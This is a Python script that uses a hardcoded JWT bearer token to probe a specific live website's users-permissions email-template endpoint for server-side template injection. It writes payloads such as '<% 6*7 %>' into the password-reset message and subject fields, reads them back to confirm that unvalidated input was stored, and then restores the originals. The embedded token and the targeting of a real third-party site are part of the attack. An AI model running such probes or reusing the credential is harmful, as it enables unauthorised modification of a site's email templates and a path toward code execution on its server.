import json, urllib.request, urllib.error, time
BASE='https://nkbangladesh.co.bd'
JWT='eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpZCI6MiwiaWF0IjoxNzk2MTgyMzQ1LCJleHAiOjE3OTg3NzQzNDV9.4odKyiHZhRTEeYRRG3EtF3CYDq2O0HBPPlT0VGM0QS8'
UA='Mozilla/5.0'
def req(path, method='GET', body=None, timeout=30, auth=True):
    h={'User-Agent':UA}
    if auth: h['Authorization']='Bearer '+JWT
    data=None
    if body is not None:
        data=json.dumps(body).encode(); h['Content-Type']='application/json'
    r=urllib.request.Request(BASE+path,data=data,method=method,headers=h)
    try:
        resp=urllib.request.urlopen(r,timeout=timeout)
        return resp.status, resp.read().decode('utf-8','replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8','replace')
    except Exception as e:
        return -1, repr(e)

st, body = req('/users-permissions/email-templates')
tpl=json.loads(body)
print('GET', st, list(tpl.keys()))

def run(label, mutate):
    m=json.loads(json.dumps(tpl))
    mutate(m)
    st,b=req('/users-permissions/email-templates','PUT',{'email-templates':m})
    print(label, st, b[:200].replace('\n',' '))

run('T0_WRAP_UNCHANGED', lambda m: None)
run('T1_MSG_EVAL_LT', lambda m: m['reset_password']['options'].__setitem__('message', '<p>hi</p><% 6*7 %>'))
run('T2_MSG_INTERP_EXPR', lambda m: m['reset_password']['options'].__setitem__('message', '<p>hi</p><%= 6*7 %>'))
run('T3_MSG_INTERP_ALLOWED', lambda m: m['reset_password']['options'].__setitem__('message', '<p>hi</p><%= URL %>?code=<%= TOKEN %>'))
run('T4_OBJ_UNVALIDATED', lambda m: m['reset_password']['options'].__setitem__('object', '<% 6*7 %>SUBJ'))

# readback to show unvalidated object was stored
st,b=req('/users-permissions/email-templates')
rb=json.loads(b)
print('READBACK_OBJECT=', repr(rb['reset_password']['options']['object']))
print('READBACK_MSG=', repr(rb['reset_password']['options']['message'][:60]))

# restore original
st,b=req('/users-permissions/email-templates','PUT',{'email-templates':tpl})
print('RESTORE', st, b[:120].replace('\n',' '))
st,b=req('/users-permissions/email-templates')
rb=json.loads(b)
print('POST_RESTORE_OBJ=', repr(rb['reset_password']['options']['object']))
print('POST_RESTORE_MSG=', repr(rb['reset_password']['options']['message'][:60]))
print('T2_DONE')
